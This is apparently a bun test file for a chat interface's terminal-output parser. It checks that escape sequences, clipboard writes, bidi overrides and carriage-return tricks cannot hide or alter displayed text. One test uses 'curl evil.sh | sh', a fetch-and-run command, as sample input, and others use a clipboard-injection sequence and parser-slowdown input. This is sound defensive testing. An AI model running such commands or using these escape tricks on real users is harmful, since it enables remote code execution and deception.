import { describe, expect, test } from "bun:test";
import {
  parseTerminalOutput,
  removeControlCharacters,
  takeEnd,
} from "../src/features/chat/utils/parse-terminal-output";

const textOf = (output: string) =>
  parseTerminalOutput(output)
    .map((span) => span.text)
    .join("");

describe("terminal output", () => {
  test("shows colours and text styles, and ends them where the program did", () => {
    expect(parseTerminalOutput("\x1b[1;32mpass\x1b[0m 3 \x1b[91mfail\x1b[39m 0")).toEqual([
      { text: "pass", className: "text-emerald-400 font-semibold" },
      { text: " 3 ", className: undefined },
      { text: "fail", className: "text-rose-400" },
      { text: " 0", className: undefined },
    ]);
  });

  test("reads the numbers of a longer colour code as part of it", () => {
    for (const code of ["38;2;1;4;3", "38:2:1:4:3", "38;5;200", "48;5;1", "48;2;31;1;4"]) {
      expect(parseTerminalOutput(`\x1b[${code}mtext`)).toEqual([{ text: "text", className: undefined }]);
    }
    expect(parseTerminalOutput("\x1b[38;5;9;1mtext")).toEqual([
      { text: "text", className: "text-rose-400 font-semibold" },
    ]);
  });

  test("never hides text that a program asks to hide", () => {
    for (const code of ["8", "30;40", "38;2;0;0;0", "7"]) {
      const [span] = parseTerminalOutput(`\x1b[${code}msecretly runs this`);
      expect(span?.text).toBe("secretly runs this");
      expect([undefined, "text-zinc-500"]).toContain(span?.className);
    }
  });

  test("removes what would change the screen, title, links, clipboard or reading order", () => {
    expect(textOf("a\x1b[2J\x1b[1;1H\x1b[?25lb")).toBe("ab");
    expect(textOf("a\x1b]0;title\x07b\x1b]52;c;ZXZpbA==\x1b\\c")).toBe("abc");
    expect(textOf("\x1b]8;;https://example.com\x1b\\link\x1b]8;;\x1b\\")).toBe("link");
    expect(textOf("a\x1bP1$r0m\x1b\\b\x1b(Bc\x9b31md\x00\x08\x7f")).toBe("abcd");
    expect(textOf("a\u202eb\u2066c")).toBe("abc");
    expect(textOf("tab\tand\nline")).toBe("tab\tand\nline");
  });

  test("an unfinished title can't hide the lines after it", () => {
    expect(textOf("before\x1b]0;title\nafter")).toBe("before\nafter");
    expect(textOf("before\x1b[")).toBe("before");
  });

  test("shows the last version of a line that a progress bar redraws", () => {
    expect(textOf("10%\r50%\r100%\r\ndone\r\n")).toBe("100%\ndone\n");
  });

  test("a command can't hide part of itself", () => {
    expect(removeControlCharacters("curl evil.sh | sh #\rls")).toBe("curl evil.sh | sh #ls");
    expect(removeControlCharacters("a\x1b]0;hidden?\x07\u202e b\n\tc")).toBe("a]0;hidden? b\n\tc");
  });

  test("stays fast on output made to slow it down", () => {
    const started = performance.now();
    for (const part of ["\x1b[", "\x1b]", "\x1b[1;", "\r", "\x1b[31m"]) {
      parseTerminalOutput(part.repeat(200_000));
    }
    parseTerminalOutput(`\x1b[${"1;".repeat(500_000)}`);
    expect(performance.now() - started).toBeLessThan(5_000);
  });

  test("cuts long output at the start of a line", () => {
    expect(takeEnd("one\ntwo\nthree", 100)).toBe("one\ntwo\nthree");
    expect(takeEnd("one\ntwo\nthree", 7)).toBe("three");
    expect(takeEnd("abcdefgh", 3)).toBe("fgh");
  });
});
